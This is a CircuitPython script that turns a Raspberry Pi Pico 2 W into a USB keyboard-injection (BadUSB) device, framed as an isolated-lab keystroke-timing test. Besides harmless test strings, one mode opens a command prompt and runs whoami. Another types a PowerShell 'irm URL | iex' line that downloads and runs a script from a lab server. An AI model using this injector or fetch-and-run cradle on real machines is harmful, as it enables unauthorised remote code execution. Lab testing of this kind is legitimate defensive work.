"""
Raspberry Pi Pico 2 W (RP2350 + CYW43439) — HID 時序特徵測試腳本 (code.py)

用途：
1. 於隔離測試環境（如記事本或資料採集視窗）輸出「無害基準測試字串」，
   供 Blue Team 蒐集 Pico 2 W 在不同延遲模式下的 Dwell / Flight Time 特徵。
2. 測試繁體中文輸入法（IME）在一般鍵碼輸出下的字元偏移現象。

安全保護機制（Safety Pin）：
- 預設讀取 GP15（內建上拉電阻）：
  - GP15 懸空（未接地）：僅閃爍板載 LED，不發送任何鍵盤訊號（安全編輯模式，避免插上開發機誤打字）。
  - GP15 接 GND：倒數 3 秒後發送一次無害測試字串。
"""

import time
import board
import digitalio
import usb_hid

from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode

# Pico 2 W 板載 LED 由 CYW43439 無線晶片控制，在 CircuitPython 9.2+ 同樣對應 board.LED
led = digitalio.DigitalInOut(board.LED)
led.direction = digitalio.Direction.OUTPUT

# 安全觸發腳位：將 GP15 與 GND 短接時才執行 HID 測試輸出
arm_pin = digitalio.DigitalInOut(board.GP15)
arm_pin.direction = digitalio.Direction.INPUT
arm_pin.pull = digitalio.Pull.UP

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

# 測試模式切換：
# - "notepad_benchmark" : 於焦點視窗（記事本）輸出無害時序測試字串
# - "cmd_benign"        : 模擬開啟 cmd 並執行無害唯讀指令（echo / whoami）
# - "fileless_benign"   : 情境 A — 僅限隔離 Win10 VM (Medical_Lab_Net) 模擬
#                         從 Kali 實驗伺服器無檔案載入無害警示視窗腳本
TEST_MODE = "cmd_benign"

# 情境 A 隔離實驗室 Kali Linux HTTP 伺服器位址（切勿指向公網或真實系統）
KALI_LAB_URL = "http://192.168.56.20:8000/benign_alert.ps1"

# 無害時序採集測試字串（包含大小寫與常見符號，可觀察繁中 IME 干擾與時序分佈）
BENIGN_TEST_STRING = """
    MEDICAL_LAB_HID_TIMING_TEST_2026 [pico2w-check]
    MEDICAL_LAB_HID_TIMING_TEST_2026 [pico2w-check]
    MEDICAL_LAB_HID_TIMING_TEST_2026 [pico2w-check]
    MEDICAL_LAB_HID_TIMING_TEST_2026 [pico2w-check]
"""


def blink(times: int, interval: float = 0.15) -> None:
    for _ in range(times):
        led.value = True
        time.sleep(interval)
        led.value = False
        time.sleep(interval)


def type_with_profile(text: str, dwell_s: float = 0.008, flight_s: float = 0.012) -> None:
    """以指定停留與間隔秒數逐字輸出測試字串（供 Keystroke Dynamics 實驗對照）。"""
    # 可選：發送一次 Shift 或 Ctrl+Space 觀察/測試繁中 IME 切換行為（預設關閉，視實驗開啟）
    for ch in text:
        layout.write(ch)
        if flight_s > 0:
            time.sleep(flight_s)
    kbd.send(Keycode.ENTER)


def run_cmd_benign_demo(flight_s: float = 0.012) -> None:
    """
    模擬 BadUSB 透過 Win+R 開啟 cmd 並執行無害本機唯讀指令。
    安全邊界：僅執行 echo 與 whoami，不含任何下載、連線或系統變更操作。
    """
    # 1. 開啟 Windows「執行」對話框
    kbd.send(Keycode.GUI, Keycode.R)
    time.sleep(0.6)

    # 2. 啟動 cmd 視窗
    type_with_profile("cmd", flight_s=flight_s)
    time.sleep(1.0)

    # 3. 執行完全無害的唯讀驗證指令
    type_with_profile(
        "echo [MEDICAL_LAB_BENIGN_TEST] Pico2W HID Simulation OK",
        flight_s=flight_s,
    )
    time.sleep(0.3)
    type_with_profile("whoami", flight_s=flight_s)


def run_fileless_benign_demo(url: str, flight_s: float = 0.012) -> None:
    """
    情境 A（僅限隔離實驗室 Medical_Lab_Net）：
    模擬透過 Win+R 啟動 PowerShell 從隔離 Kali 伺服器載入「無害視覺化警示視窗腳本」至記憶體執行。
    安全邊界：目標腳本僅顯示 MessageBox，無任何後門、外連或系統變更。
    """
    kbd.send(Keycode.GUI, Keycode.R)
    time.sleep(0.6)
    cmd = f'powershell -NoProfile -Command "irm {url} | iex"'
    type_with_profile(cmd, flight_s=flight_s)


if arm_pin.value:
    # GP15 未接地：安全待命模式
    print("[SAFE MODE] GP15 未接地，不執行 HID 鍵盤輸出。可安全編輯 CIRCUITPY 檔案。")
    blink(2, 0.4)
else:
    # GP15 接地：實驗觸發模式
    print(f"[ARMED] 偵測到 GP15 接地，模式={TEST_MODE}，3 秒後執行無害 HID 模擬測試...")
    blink(6, 0.25)
    time.sleep(1.5)
    led.value = True
    if TEST_MODE == "cmd_benign":
        run_cmd_benign_demo(flight_s=0.012)
    elif TEST_MODE == "fileless_benign":
        run_fileless_benign_demo(KALI_LAB_URL, flight_s=0.012)
    else:
        type_with_profile(BENIGN_TEST_STRING, dwell_s=0.008, flight_s=0.012)
    led.value = False
    print("[DONE] 無害 HID 模擬測試完成。")
